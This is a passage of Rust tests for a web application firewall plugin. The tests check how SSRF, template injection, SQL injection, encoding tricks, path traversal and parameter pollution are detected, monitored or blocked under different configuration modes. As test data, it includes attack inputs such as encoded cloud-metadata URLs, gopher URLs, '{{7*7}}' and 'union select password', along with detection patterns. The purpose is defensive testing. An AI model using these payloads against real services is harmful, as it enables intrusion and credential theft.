    // These assert that the SSRF query mirrors FIRE (monitored hits), not that
    // they block; `ssrf_query_mirrors_enforce_at_paranoia_1` covers blocking
    // separately. A bare `{}` is no longer admissible because `mode` defaults to
    // `enforce` and the built-in pack is monitor-only (issue #3928), so state the
    // monitor posture these assertions already assume.
    let plugin = waf(json!({ "mode": "monitor" })).unwrap();

    let https = authorize_query(&plugin, "/redirect", "next=https://example.com/path").await;
    assert!(!monitored(&https, "FE-SSRF-001-Q"));
    assert!(!monitored(&https, "FE-SSRF-002-Q"));
    assert_eq!(
        https.metadata.get("waf.action").map(String::as_str),
        Some("clean")
    );

    // QueryValues, not FullUrl: a version-like path must not be a substring hit.
    let mut path_version = ctx("GET", "/api/v10.1.2.3");
    path_version.set_raw_query_string("q=ok".into());
    let _ = plugin.authorize(&mut path_version).await;
    assert!(!monitored(&path_version, "FE-SSRF-001-Q"));

    // Level-1 SSRF rules claim dotted IPv4 and named metadata endpoints only;
    // alternate loopback spellings (`[::1]`, decimal, hex) are FE-SSRF-003 at
    // paranoia level 2.
    let ipv6 = authorize_query(&plugin, "/w/rec", "u=http://[::1]/latest/meta-data/").await;
    assert!(!monitored(&ipv6, "FE-SSRF-001-Q"));
    let decimal = authorize_query(&plugin, "/w/rec", "u=http://2130706433/").await;
    assert!(!monitored(&decimal, "FE-SSRF-001-Q"));
}

#[tokio::test]
async fn ssrf_encoded_query_values_match_after_layered_decode() {
    // These assert that the SSRF query mirrors FIRE (monitored hits), not that
    // they block; `ssrf_query_mirrors_enforce_at_paranoia_1` covers blocking
    // separately. A bare `{}` is no longer admissible because `mode` defaults to
    // `enforce` and the built-in pack is monitor-only (issue #3928), so state the
    // monitor posture these assertions already assume.
    let plugin = waf(json!({ "mode": "monitor" })).unwrap();

    let percent = authorize_query(
        &plugin,
        "/w/rec",
        "u=http%3A%2F%2F169.254.169.254%2Flatest%2Fmeta-data%2F",
    )
    .await;
    assert!(monitored(&percent, "FE-SSRF-001-Q"));

    let percent_gopher =
        authorize_query(&plugin, "/w/rec", "u=gopher%3A%2F%2Fexample.com%2F").await;
    assert!(monitored(&percent_gopher, "FE-SSRF-002-Q"));

    // After query-component percent-decode this is `169&#46;254&#46;169&#46;254`;
    // the bounded layered HTML-entity pass reduces it to the metadata IP.
    let stacked = authorize_query(
        &plugin,
        "/w/rec",
        "u=http://169%26%2346%3B254%26%2346%3B169%26%2346%3B254/",
    )
    .await;
    assert!(monitored(&stacked, "FE-SSRF-001-Q"));
}

#[tokio::test]
async fn ssrf_body_and_query_parity_for_metadata_and_gopher() {
    // These assert that the SSRF query mirrors FIRE (monitored hits), not that
    // they block; `ssrf_query_mirrors_enforce_at_paranoia_1` covers blocking
    // separately. A bare `{}` is no longer admissible because `mode` defaults to
    // `enforce` and the built-in pack is monitor-only (issue #3928), so state the
    // monitor posture these assertions already assume.
    let plugin = waf(json!({ "mode": "monitor" })).unwrap();

    let body_metadata =
        scan_text_plain_body(&plugin, b"http://169.254.169.254/latest/meta-data/").await;
    assert!(monitored(&body_metadata, "FE-SSRF-001"));

    let query_metadata = authorize_query(
        &plugin,
        "/w/rec",
        "u=http://169.254.169.254/latest/meta-data/",
    )
    .await;
    assert!(monitored(&query_metadata, "FE-SSRF-001-Q"));
    assert!(!monitored(&query_metadata, "FE-SSRF-001"));

    let body_gopher = scan_text_plain_body(&plugin, b"gopher://example.com/").await;
    assert!(monitored(&body_gopher, "FE-SSRF-002"));

    let query_gopher = authorize_query(&plugin, "/w/rec", "u=gopher://example.com/").await;
    assert!(monitored(&query_gopher, "FE-SSRF-002-Q"));
    assert!(!monitored(&query_gopher, "FE-SSRF-002"));
}

#[tokio::test]
async fn ssti_arithmetic_probe_fires_but_plain_template_does_not_at_default_paranoia() {
    let plugin = waf(json!({ "mode": "monitor" })).unwrap();

    let mut probe_ctx = ctx("POST", "/submit");
    probe_ctx
        .headers
        .insert("content-type".into(), "application/json".into());
    let headers = probe_ctx.headers.clone();
    let _ = plugin
        .on_final_request_body_with_context(&mut probe_ctx, &headers, br#"{"name":"{{7*7}}"}"#)
        .await;
    assert!(monitored(&probe_ctx, "FE-SSTI-002"));

    // A plain template variable is not an attack. The broad `{{...}}` marker
    // (FE-SSTI-001) is now gated behind paranoia_level >= 2, so nothing fires.
    let mut plain_ctx = ctx("POST", "/submit");
    plain_ctx
        .headers
        .insert("content-type".into(), "application/json".into());
    let headers = plain_ctx.headers.clone();
    let _ = plugin
        .on_final_request_body_with_context(
            &mut plain_ctx,
            &headers,
            br#"{"template":"Hello {{ username }}"}"#,
        )
        .await;
    assert!(!plain_ctx.metadata.contains_key("waf.rule_hits"));
}

#[tokio::test]
async fn retuned_loud_rules_are_silent_at_default_paranoia() {
    let plugin = waf(json!({ "mode": "monitor" })).unwrap();

    // Hex color `#fff` previously tripped the SQL-comment-token rule
    // (FE-SQLI-004), now gated to paranoia_level >= 2.
    let mut color_ctx = ctx("GET", "/search");
    color_ctx.set_raw_query_string("color=#fff".into());
    let _ = plugin.authorize(&mut color_ctx).await;
    assert!(!monitored(&color_ctx, "FE-SQLI-004"));

    // A bare URL in a query parameter previously tripped FE-RFI-001.
    let mut url_ctx = ctx("GET", "/redirect");
    url_ctx.set_raw_query_string("next=https://example.com/path".into());
    let _ = plugin.authorize(&mut url_ctx).await;
    assert!(!monitored(&url_ctx, "FE-RFI-001"));
    // Public HTTPS URLs must not trip the paranoia-1 SSRF query mirrors.
    assert!(!monitored(&url_ctx, "FE-SSRF-001-Q"));
    assert!(!monitored(&url_ctx, "FE-SSRF-002-Q"));
}

#[tokio::test]
async fn raised_paranoia_level_reactivates_retuned_rules() {
    let plugin = waf(json!({ "mode": "monitor", "paranoia_level": 2 })).unwrap();
    let mut url_ctx = ctx("GET", "/redirect");
    url_ctx.set_raw_query_string("next=https://example.com/path".into());
    let _ = plugin.authorize(&mut url_ctx).await;
    assert!(monitored(&url_ctx, "FE-RFI-001"));
}

#[test]
fn enforce_mode_rejects_monitor_only_default_ruleset() {
    let err = Waf::new(&json!({
        "mode": "enforce",
        "include_default_rules": true
    }))
    .unwrap_err();
    assert!(err.contains("no enabled enforcement path"));
    assert!(err.contains("default_rule_action"));
    assert!(err.contains("rule_modes"));
    let shared = ferrum_edge::plugins::validate_plugin_config(
        "waf",
        &json!({
            "mode": "enforce",
            "include_default_rules": true
        }),
    )
    .unwrap_err();
    assert!(shared.contains("no enabled enforcement path"));
}

#[test]
fn monitor_mode_allows_monitor_only_default_ruleset() {
    waf(json!({
        "mode": "monitor",
        "include_default_rules": true
    }))
    .unwrap();
}

#[test]
fn enforce_mode_allows_default_rule_action_enforce() {
    waf(json!({
        "mode": "enforce",
        "default_rule_action": "enforce"
    }))
    .unwrap();
}

#[test]
fn enforce_mode_allows_rule_modes_opt_in() {
    waf(json!({
        "mode": "enforce",
        "rule_modes": { "FE-XSS-001": "enforce" }
    }))
    .unwrap();
}

#[test]
fn enforce_mode_rejects_when_only_enforce_rule_is_disabled() {
    let err = Waf::new(&json!({
        "mode": "enforce",
        "rule_modes": { "FE-XSS-001": "enforce" },
        "disabled_default_rules": ["FE-XSS-001"]
    }))
    .unwrap_err();
    assert!(err.contains("no enabled enforcement path"));
}

#[test]
fn enforce_mode_allows_scoring_without_enforce_rules() {
    waf(json!({
        "mode": "enforce",
        "scoring": { "enabled": true, "block_threshold": 5 }
    }))
    .unwrap();
}

#[test]
fn enforce_mode_rejects_scoring_without_an_inspected_http_rule() {
    let err = Waf::new(&json!({
        "mode": "enforce",
        "include_default_rules": false,
        "scoring": { "enabled": true, "block_threshold": 5 },
        "stream": {
            "inspect_tcp": false,
            "inspect_udp": false,
            "inspect_response": false,
            "signatures": [{
                "id": "STREAM-MONITOR",
                "pattern": "marker",
                "action": "monitor"
            }]
        }
    }))
    .unwrap_err();
    assert!(err.contains("no enabled enforcement path"));
}

#[test]
fn enforce_mode_rejects_rule_on_a_disabled_response_surface() {
    let err = Waf::new(&json!({
        "mode": "enforce",
        "include_default_rules": false,
        "response_inspection": false,
        "custom_rules": [{
            "id": "RESPONSE-ONLY",
            "category": "custom",
            "target": "response_headers",
            "pattern": "secret",
            "match_kind": "contains",
            "action": "enforce"
        }]
    }))
    .unwrap_err();
    assert!(err.contains("no enabled enforcement path"));
}

#[test]
fn enforce_mode_rejects_unreachable_stream_enforce_signature() {
    let err = Waf::new(&json!({
        "mode": "enforce",
        "include_default_rules": false,
        "stream": {
            "inspect_tcp": false,
            "inspect_udp": false,
            "inspect_response": false,
            "signatures": [{
                "id": "STREAM-ENFORCE",
                "pattern": "marker",
                "action": "enforce"
            }]
        }
    }))
    .unwrap_err();
    assert!(err.contains("no enabled enforcement path"));
}

#[test]
fn enforce_mode_allows_on_body_too_large_block_with_monitor_only_rules() {
    // Resource-bound enforcement with observation-only rules is a real
    // posture: `block` rejects oversize bodies because the mode is enforce.
    waf(json!({
        "mode": "enforce",
        "on_body_too_large": "block"
    }))
    .unwrap();
}

#[test]
fn enforce_mode_allows_on_body_too_large_block_with_monitor_body_rule() {
    let plugin = waf(json!({
        "mode": "enforce",
        "include_default_rules": false,
        "on_body_too_large": "block",
        "custom_rules": [monitor_request_body_rule()]
    }))
    .unwrap();

    let mut request = body_ctx();
    request
        .headers
        .insert("content-encoding".into(), "gzip".into());
    let headers = request.headers.clone();

    // The representation gate must decode governed compressed bodies before
    // applying the size cap, even when `block` is the only enforcement path.
    assert!(plugin.enforces_final_request_body_policy(&request, &headers, b"compressed-body"));
}

#[test]
fn monitor_mode_with_on_body_too_large_block_does_not_claim_encoded_bodies() {
    // Boundary guard for the enforce-mode widening above: ONLY an enforce-mode
    // `block` disposition may claim the final request representation. A monitor
    // instance observes and logs, so an unscannable body there is a lost
    // observation, never a protection-mechanism failure — claiming it would
    // convert a non-blocking configuration into a fail-closed 400 on an
    // ordinary compressed upload.
    let plugin = waf(json!({
        "mode": "monitor",
        "include_default_rules": false,
        "on_body_too_large": "block",
        "custom_rules": [monitor_request_body_rule()]
    }))
    .unwrap();

    let mut request = body_ctx();
    request
        .headers
        .insert("content-encoding".into(), "gzip".into());
    let headers = request.headers.clone();

    assert!(!plugin.enforces_final_request_body_policy(&request, &headers, b"compressed-body"));
}

#[test]
fn enforce_mode_rejects_on_body_too_large_skip() {
    let err = Waf::new(&json!({
        "mode": "enforce",
        "on_body_too_large": "skip"
    }))
    .unwrap_err();
    assert!(err.contains("no enabled enforcement path"));
}

#[test]
fn enforce_mode_rejects_on_body_too_large_scan_truncated() {
    let err = Waf::new(&json!({
        "mode": "enforce",
        "on_body_too_large": "scan_truncated"
    }))
    .unwrap_err();
    assert!(err.contains("no enabled enforcement path"));
}

#[test]
fn enforce_mode_rejects_on_body_too_large_block_without_body_inspection() {
    // `block` only fires from the body-inspection hook. With both body
    // surfaces off it cannot reject, so it must not satisfy the gate.
    let err = Waf::new(&json!({
        "mode": "enforce",
        "on_body_too_large": "block",
        "request_body_inspection": false,
        "response_inspection": false,
        "response_body_inspection": false
    }))
    .unwrap_err();
    assert!(err.contains("no enabled enforcement path"));
}

#[test]
fn enforce_mode_rejects_on_body_too_large_block_without_body_rules() {
    // A query-only monitor rule never enters clamp_body, so `block` is not
    // reachable even though the setting is present.
    let err = Waf::new(&json!({
        "mode": "enforce",
        "include_default_rules": false,
        "on_body_too_large": "block",
        "custom_rules": [{
            "id": "CUSTOM-QUERY-MONITOR",
            "name": "query observer",
            "category": "custom",
            "severity": "high",
            "target": "query_values",
            "match_kind": "contains",
            "pattern": "observe-only",
            "action": "monitor"
        }]
    }))
    .unwrap_err();
    assert!(err.contains("no enabled enforcement path"));
}

#[tokio::test]
async fn default_rule_action_enforce_blocks_built_in_rules() {
    // The crux of gap 1.1: a single switch flips the built-in pack from
    // monitor-only to enforcing, instead of one rule_modes entry per rule.
    let plugin = waf(json!({
        "mode": "enforce",
        "default_rule_action": "enforce"
    }))
    .unwrap();
    let mut ctx = ctx("GET", "/search");
    ctx.set_raw_query_string("q=union+select+1".into());

    let result = plugin.authorize(&mut ctx).await;

    assert!(matches!(result, PluginResult::Reject { .. }));
    assert_eq!(
        ctx.metadata
            .get("waf.first_blocking_rule")
            .map(String::as_str),
        Some("FE-SQLI-001")
    );
}

#[tokio::test]
async fn default_rule_action_enforce_monitors_when_global_mode_is_monitor() {
    let plugin = waf(json!({
        "mode": "monitor",
        "default_rule_action": "enforce"
    }))
    .unwrap();
    let mut ctx = ctx("GET", "/search");
    ctx.set_raw_query_string("q=union+select+1".into());

    let result = plugin.authorize(&mut ctx).await;

    assert!(matches!(result, PluginResult::Continue));
    assert_eq!(
        ctx.metadata.get("waf.action").map(String::as_str),
        Some("monitored")
    );
    assert!(!ctx.metadata.contains_key("waf.first_blocking_rule"));
}

fn assert_waf_stdout_hit_action(logs: &str, effective: &str, configured: &str) {
    assert!(
        logs.contains(&format!("action={effective}")),
        "expected effective action={effective} in logs: {logs}"
    );
    assert!(
        logs.contains(&format!("rule_action={configured}")),
        "expected configured rule_action={configured} in logs: {logs}"
    );
    assert!(
        !logs
            .split_whitespace()
            .any(|field| field.trim_end_matches(',') == "action=block"),
        "must not log the legacy exact action=block field: {logs}"
    );
}

#[tokio::test]
async fn log_to_stdout_monitor_mode_logs_monitored_effective_action() {
    let (logs, guard) = super::plugin_utils::capture_debug_logs();
    let plugin = waf(json!({
        "mode": "monitor",
        "default_rule_action": "enforce",
        "log_to_stdout": true
    }))
    .unwrap();
    let mut ctx = ctx("GET", "/search");
    ctx.set_raw_query_string("q=%27%20OR%201%3D1".into());

    let result = plugin.authorize(&mut ctx).await;
    drop(guard);

    assert!(matches!(result, PluginResult::Continue));
    assert_eq!(
        ctx.metadata.get("waf.action").map(String::as_str),
        Some("monitored")
    );
    let captured = logs.contents();
    assert!(
        captured.contains("WAF rule matched"),
        "expected per-hit diagnostic: {captured}"
    );
    assert_waf_stdout_hit_action(&captured, "monitored", "enforce");
}

#[tokio::test]
async fn log_to_stdout_enforce_mode_logs_blocked_effective_action() {
    let (logs, guard) = super::plugin_utils::capture_debug_logs();
    let plugin = waf(json!({
        "rule_modes": { "FE-SQLI-002": "enforce" },
        "log_to_stdout": true
    }))
    .unwrap();
    let mut ctx = ctx("GET", "/search");
    ctx.set_raw_query_string("q=%27%20OR%201%3D1".into());

    let result = plugin.authorize(&mut ctx).await;
    drop(guard);

    assert!(matches!(result, PluginResult::Reject { .. }));
    assert_eq!(
        ctx.metadata.get("waf.action").map(String::as_str),
        Some("blocked")
    );
    let captured = logs.contents();
    assert!(
        captured.contains("WAF rule matched"),
        "expected per-hit diagnostic: {captured}"
    );
    assert_waf_stdout_hit_action(&captured, "blocked", "enforce");
}

#[tokio::test]
async fn log_to_stdout_stream_monitor_mode_logs_monitored_effective_action() {
    let (logs, guard) = super::plugin_utils::capture_debug_logs();
    let plugin = waf(json!({
        "mode": "monitor",
        "include_default_rules": false,
        "log_to_stdout": true,
        "stream": {
            "signatures": [{
                "id": "STREAM-SQLI-1",
                "pattern": "(?i)union\\s+select",
                "severity": "high",
                "action": "enforce"
            }]
        }
    }))
    .unwrap();
    let mut sctx = stream_ctx(b"id=1 union select 1", StreamBytesKind::PlaintextWire);

    let result = plugin.on_stream_connect(&mut sctx).await;
    drop(guard);

    assert!(matches!(result, PluginResult::Continue));
    let md = sctx.metadata.as_ref().expect("metadata set on monitor");
    assert_eq!(md.get("waf.action").map(String::as_str), Some("monitored"));
    let captured = logs.contents();
    assert!(
        captured.contains("WAF stream signature matched"),
        "expected per-hit stream diagnostic: {captured}"
    );
    assert_waf_stdout_hit_action(&captured, "monitored", "enforce");
}

#[tokio::test]
async fn rule_modes_still_overrides_default_rule_action() {
    let plugin = waf(json!({
        "mode": "enforce",
        "default_rule_action": "enforce",
        "rule_modes": { "FE-SQLI-001": "monitor" }
    }))
    .unwrap();
    let mut ctx = ctx("GET", "/search");
    ctx.set_raw_query_string("q=union+select+1".into());

    let result = plugin.authorize(&mut ctx).await;

    assert!(matches!(result, PluginResult::Continue));
    assert_eq!(
        ctx.metadata.get("waf.action").map(String::as_str),
        Some("monitored")
    );
}

fn bulk_enforce_waf() -> Waf {
    waf(json!({
        "mode": "enforce",
        "default_rule_action": "enforce",
        "paranoia_level": 1
    }))
    .unwrap()
}

async fn scan_form_body(plugin: &Waf, body: &[u8]) -> (PluginResult, RequestContext) {
    let mut ctx = ctx("POST", "/w/encoding");
    ctx.headers.insert(
        "content-type".into(),
        "application/x-www-form-urlencoded".into(),
    );
    let headers = ctx.headers.clone();
    let result = plugin
        .on_final_request_body_with_context(&mut ctx, &headers, body)
        .await;
    (result, ctx)
}

fn assert_encoding_monitored(result: &PluginResult, ctx: &RequestContext, rule_id: &str) {
    assert!(
        matches!(result, PluginResult::Continue),
        "expected continue for {rule_id}, got {result:?}"
    );
    assert!(
        monitored(ctx, rule_id),
        "expected {rule_id} in {:?}",
        ctx.metadata.get("waf.rule_hits")
    );
    assert_eq!(
        ctx.metadata.get("waf.action").map(String::as_str),
        Some("monitored")
    );
    assert!(!ctx.metadata.contains_key("waf.first_blocking_rule"));
}

#[tokio::test]
async fn default_posture_monitors_encoding_heuristics() {
    let plugin = waf(json!({ "mode": "monitor" })).unwrap();
    let (result, ctx) = scan_form_body(&plugin, b"code=SAVE50%25").await;
    assert_encoding_monitored(&result, &ctx, "FE-ENCODING-001");
}

#[tokio::test]
async fn bulk_enforce_monitors_benign_save50_percent_body() {
    let plugin = bulk_enforce_waf();
    let (result, ctx) = scan_form_body(&plugin, b"code=SAVE50%25").await;
    assert_encoding_monitored(&result, &ctx, "FE-ENCODING-001");
}

#[tokio::test]
async fn bulk_enforce_monitors_save50_percent_query() {
    let plugin = bulk_enforce_waf();
    let mut ctx = ctx("GET", "/w/encoding");
    ctx.set_raw_query_string("code=SAVE50%25".into());
    let result = plugin.authorize(&mut ctx).await;
    assert_encoding_monitored(&result, &ctx, "FE-ENCODING-001");
}

#[tokio::test]
async fn bulk_enforce_monitors_null_byte_encoding() {
    let plugin = bulk_enforce_waf();
    let (result, ctx) = scan_form_body(&plugin, b"foo%00bar").await;
    assert_encoding_monitored(&result, &ctx, "FE-ENCODING-001");
}

#[tokio::test]
async fn bulk_enforce_monitors_overlong_utf8_encoding() {
    let plugin = bulk_enforce_waf();
    let (result, ctx) = scan_form_body(&plugin, b"foo%c0%aebar").await;
    assert_encoding_monitored(&result, &ctx, "FE-ENCODING-002");
}

#[tokio::test]
async fn rule_modes_promotes_encoding_double_encode_to_enforce() {
    let plugin = waf(json!({
        "mode": "enforce",
        "default_rule_action": "enforce",
        "rule_modes": { "FE-ENCODING-001": "enforce" }
    }))
    .unwrap();
    let (result, ctx) = scan_form_body(&plugin, b"code=SAVE50%25").await;
    assert!(matches!(result, PluginResult::Reject { .. }));
    assert_eq!(
        ctx.metadata.get("waf.action").map(String::as_str),
        Some("blocked")
    );
    assert_eq!(
        ctx.metadata
            .get("waf.first_blocking_rule")
            .map(String::as_str),
        Some("FE-ENCODING-001")
    );
}

#[tokio::test]
async fn rule_modes_promotes_encoding_overlong_to_enforce() {
    let plugin = waf(json!({
        "mode": "enforce",
        "default_rule_action": "enforce",
        "rule_modes": { "FE-ENCODING-002": "enforce" }
    }))
    .unwrap();
    let (overlong, overlong_ctx) = scan_form_body(&plugin, b"foo%c0%aebar").await;
    assert!(matches!(overlong, PluginResult::Reject { .. }));
    assert_eq!(
        overlong_ctx
            .metadata
            .get("waf.first_blocking_rule")
            .map(String::as_str),
        Some("FE-ENCODING-002")
    );

    let (coupon, coupon_ctx) = scan_form_body(&plugin, b"code=SAVE50%25").await;
    assert_encoding_monitored(&coupon, &coupon_ctx, "FE-ENCODING-001");
}

#[tokio::test]
async fn rule_override_action_promotes_encoding_to_enforce() {
    let plugin = waf(json!({
        "mode": "enforce",
        "default_rule_action": "enforce",
        "rule_overrides": { "FE-ENCODING-001": { "action": "enforce" } }
    }))
    .unwrap();
    let (result, ctx) = scan_form_body(&plugin, b"foo%00bar").await;
    assert!(matches!(result, PluginResult::Reject { .. }));
    assert_eq!(
        ctx.metadata
            .get("waf.first_blocking_rule")
            .map(String::as_str),
        Some("FE-ENCODING-001")
    );
}

#[tokio::test]
async fn rule_modes_can_disable_encoding_heuristic() {
    let plugin = waf(json!({
        "mode": "enforce",
        "default_rule_action": "enforce",
        "rule_modes": { "FE-ENCODING-001": "disabled" }
    }))
    .unwrap();
    let (result, ctx) = scan_form_body(&plugin, b"code=SAVE50%25").await;
    assert!(matches!(result, PluginResult::Continue));
    assert!(
        ctx.metadata
            .get("waf.rule_hits")
            .is_none_or(|hits| !hits.split(',').any(|hit| hit == "FE-ENCODING-001")),
        "disabled FE-ENCODING-001 must not record a hit, got {:?}",
        ctx.metadata.get("waf.rule_hits")
    );
    assert!(!ctx.metadata.contains_key("waf.first_blocking_rule"));
}

#[tokio::test]
async fn bulk_disabled_still_drops_encoding_heuristics() {
    let plugin = waf(json!({
        "mode": "enforce",
        "default_rule_action": "disabled",
        "rule_modes": { "FE-SQLI-001": "enforce" }
    }))
    .unwrap();
    let (encoding, encoding_ctx) = scan_form_body(&plugin, b"code=SAVE50%25").await;
    assert!(matches!(encoding, PluginResult::Continue));
    assert!(
        encoding_ctx
            .metadata
            .get("waf.rule_hits")
            .is_none_or(|hits| !hits.contains("FE-ENCODING-001"))
    );

    let mut sqli = ctx("GET", "/search");
    sqli.set_raw_query_string("q=union+select+1".into());
    let result = plugin.authorize(&mut sqli).await;
    assert!(matches!(result, PluginResult::Reject { .. }));
    assert_eq!(
        sqli.metadata
            .get("waf.first_blocking_rule")
            .map(String::as_str),
        Some("FE-SQLI-001")
    );
}

#[tokio::test]
async fn encoding_rule_modes_enforce_monitors_when_global_mode_is_monitor() {
    let plugin = waf(json!({
        "mode": "monitor",
        "default_rule_action": "enforce",
        "rule_modes": { "FE-ENCODING-001": "enforce" }
    }))
    .unwrap();
    let (result, ctx) = scan_form_body(&plugin, b"code=SAVE50%25").await;
    assert_encoding_monitored(&result, &ctx, "FE-ENCODING-001");
}

#[tokio::test]
async fn global_disabled_mode_skips_encoding_evaluation() {
    let plugin = waf(json!({
        "mode": "disabled",
        "default_rule_action": "enforce",
        "rule_modes": { "FE-ENCODING-001": "enforce" }
    }))
    .unwrap();
    let (result, ctx) = scan_form_body(&plugin, b"code=SAVE50%25").await;
    assert!(matches!(result, PluginResult::Continue));
    assert!(!ctx.metadata.contains_key("waf.rule_hits"));
    assert!(!ctx.metadata.contains_key("waf.first_blocking_rule"));
}

#[tokio::test]
async fn bulk_enforce_encoding_hit_scores_as_monitor() {
    let plugin = waf(json!({
        "mode": "enforce",
        "default_rule_action": "enforce",
        "scoring": { "enabled": true, "block_threshold": 10 }
    }))
    .unwrap();
    let (result, ctx) = scan_form_body(&plugin, b"code=SAVE50%25").await;
    assert_encoding_monitored(&result, &ctx, "FE-ENCODING-001");
    assert_eq!(ctx.metadata.get("waf.score").map(String::as_str), Some("3"));
    assert_eq!(
        ctx.metadata.get("waf.block_reason").map(String::as_str),
        None
    );
}

#[tokio::test]
async fn bulk_enforce_still_blocks_encoded_null_path_traversal() {
    // Audit: FE-PATHTRAV-003 (`%00` on the URL) inherits bulk enforce. Body
    // `%00` stays monitor via FE-ENCODING-001; URL `%00` is attack-shaped
    // path truncation and still blocks under the recommended posture.
    let plugin = bulk_enforce_waf();
    let mut ctx = ctx("GET", "/download");
    ctx.set_raw_query_string("file=foo%00bar".into());
    let result = plugin.authorize(&mut ctx).await;
    assert!(matches!(result, PluginResult::Reject { .. }));
    assert_eq!(
        ctx.metadata
            .get("waf.first_blocking_rule")
            .map(String::as_str),
        Some("FE-PATHTRAV-003")
    );
}

#[tokio::test]
async fn rule_override_attaches_fp_filter_to_built_in_rule() {
    // Gap 1.6: tune a noisy built-in without forking the rule pack.
    let plugin = waf(json!({
        "mode": "enforce",
        "default_rule_action": "enforce",
        "rule_overrides": { "FE-SQLI-001": { "fp_filters": ["union select version_id"] } }
    }))
    .unwrap();

    let mut suppressed = ctx("GET", "/report");
    suppressed.set_raw_query_string("q=union+select+version_id".into());
    assert!(matches!(
        plugin.authorize(&mut suppressed).await,
        PluginResult::Continue
    ));

    let mut blocked = ctx("GET", "/report");
    blocked.set_raw_query_string("q=union+select+password".into());
    assert!(matches!(
        plugin.authorize(&mut blocked).await,
        PluginResult::Reject { .. }
    ));
}

#[tokio::test]
async fn rule_override_fp_filter_suppresses_special_encoding_rule() {
    let plugin = waf(json!({
        "mode": "enforce",
        "default_rule_action": "enforce",
        "rule_modes": { "FE-ENCODING-001": "enforce" },
        "rule_overrides": {
            "FE-ENCODING-001": { "fp_filters": ["known%252fpath"] }
        }
    }))
    .unwrap();

    let mut suppressed = ctx("GET", "/known%252fpath");
    assert!(matches!(
        plugin.authorize(&mut suppressed).await,
        PluginResult::Continue
    ));
    assert!(!suppressed.metadata.contains_key("waf.rule_hits"));

    let mut blocked = ctx("GET", "/blocked%252fpath");
    assert!(matches!(
        plugin.authorize(&mut blocked).await,
        PluginResult::Reject { .. }
    ));
    assert_eq!(
        blocked
            .metadata
            .get("waf.first_blocking_rule")
            .map(String::as_str),
        Some("FE-ENCODING-001")
    );
}

#[tokio::test]
async fn rule_override_fp_filter_suppresses_special_hpp_rule() {
    let plugin = waf(json!({
        "mode": "enforce",
        "default_rule_action": "enforce",
        "rule_overrides": {
            "FE-HPP-001": { "fp_filters": ["role=user&role=admin"] }
        }
    }))
    .unwrap();

    let mut suppressed = ctx("GET", "/search");
    suppressed.set_raw_query_string("role=user&role=admin".into());
    assert!(matches!(
        plugin.authorize(&mut suppressed).await,
        PluginResult::Continue
    ));
    assert!(!suppressed.metadata.contains_key("waf.rule_hits"));

    let mut blocked = ctx("GET", "/search");
    blocked.set_raw_query_string("role=user&role=root".into());
    assert!(matches!(
        plugin.authorize(&mut blocked).await,
        PluginResult::Reject { .. }
    ));
    assert_eq!(
        blocked
            .metadata
            .get("waf.first_blocking_rule")
            .map(String::as_str),
        Some("FE-HPP-001")
    );
}

#[tokio::test]
async fn hpp_rule_blocks_plus_and_percent_space_key_aliases() {
    let plugin = waf(json!({
        "mode": "enforce",
        "default_rule_action": "enforce"
    }))
    .unwrap();

    let mut request = ctx("GET", "/search");
    request.set_raw_query_string("tenant+id=victim&tenant%20id=admin".into());
    assert!(matches!(
        plugin.authorize(&mut request).await,
        PluginResult::Reject { .. }
    ));
    assert_eq!(
        request
            .metadata
            .get("waf.first_blocking_rule")
            .map(String::as_str),
        Some("FE-HPP-001")
    );
}

#[tokio::test]
async fn hpp_rule_blocks_a_conflicting_duplicate_smuggled_behind_a_semicolon() {
    // Issue #6579: `tenant` occurs once under `&`-only parsing, twice with
    // conflicting values for a backend that also splits on `;`.
    let plugin = waf(json!({
        "mode": "enforce",
        "default_rule_action": "enforce"
    }))
    .unwrap();

    let mut request = ctx("GET", "/search");
    request.set_raw_query_string("tenant=admin&x=;tenant=victim".into());
    assert!(matches!(
        plugin.authorize(&mut request).await,
        PluginResult::Reject { .. }
    ));
    assert_eq!(
        request
            .metadata
            .get("waf.first_blocking_rule")
            .map(String::as_str),
        Some("FE-HPP-001")
    );
}

#[tokio::test]
async fn rule_override_scopes_built_in_rule_to_paths() {
    let plugin = waf(json!({
        "mode": "enforce",
        "default_rule_action": "enforce",
        "rule_overrides": { "FE-SQLI-001": { "conditions": { "paths": ["/api*"] } } }
    }))
    .unwrap();

    let mut outside = ctx("GET", "/public");
    outside.set_raw_query_string("q=union+select+1".into());
    assert!(matches!(
        plugin.authorize(&mut outside).await,
        PluginResult::Continue
    ));

    let mut inside = ctx("GET", "/api/users");
    inside.set_raw_query_string("q=union+select+1".into());
    assert!(matches!(
        plugin.authorize(&mut inside).await,
        PluginResult::Reject { .. }
    ));
}

#[tokio::test]
async fn rule_override_can_lower_paranoia_to_reactivate_rule() {
    let plugin = waf(json!({
        "mode": "monitor",
        "rule_overrides": { "FE-RFI-001": { "paranoia_min": 1 } }
    }))
    .unwrap();
    let mut ctx = ctx("GET", "/redirect");
    ctx.set_raw_query_string("next=https://example.com/x".into());
    let _ = plugin.authorize(&mut ctx).await;
    assert!(monitored(&ctx, "FE-RFI-001"));
}

#[tokio::test]
async fn rule_override_action_enforces_rule() {
    let plugin = waf(json!({
        "mode": "enforce",
        "rule_overrides": { "FE-SQLI-001": { "action": "enforce" } }
    }))
    .unwrap();
    let mut ctx = ctx("GET", "/search");
    ctx.set_raw_query_string("q=union+select+1".into());

    let result = plugin.authorize(&mut ctx).await;

    assert!(matches!(result, PluginResult::Reject { .. }));
    assert_eq!(
        ctx.metadata
            .get("waf.first_blocking_rule")
            .map(String::as_str),
        Some("FE-SQLI-001")
    );
}

#[tokio::test]
async fn rule_override_action_enforce_monitors_when_global_mode_is_monitor() {
    let plugin = waf(json!({
        "mode": "monitor",
        "rule_overrides": { "FE-SQLI-001": { "action": "enforce" } }
    }))
    .unwrap();
    let mut ctx = ctx("GET", "/search");
    ctx.set_raw_query_string("q=union+select+1".into());

    let result = plugin.authorize(&mut ctx).await;

    assert!(matches!(result, PluginResult::Continue));
    assert_eq!(
        ctx.metadata.get("waf.action").map(String::as_str),
        Some("monitored")
    );
    assert!(!ctx.metadata.contains_key("waf.first_blocking_rule"));
}

#[test]
fn unknown_rule_override_id_fails_construction() {
    let err = Waf::new(&json!({
        "rule_overrides": { "FE-NOPE-999": { "paranoia_min": 2 } }
    }))
    .unwrap_err();
    assert!(err.contains("rule_overrides"));
    assert!(err.contains("FE-NOPE-999"));
}

#[test]
fn unknown_rule_override_field_fails_construction() {
    let err = Waf::new(&json!({
        "rule_overrides": { "FE-SQLI-001": { "severty": "critical" } }
    }))
    .unwrap_err();
    assert!(err.contains("unknown configuration key"));
    assert!(err.contains("severty"));
}

#[tokio::test]
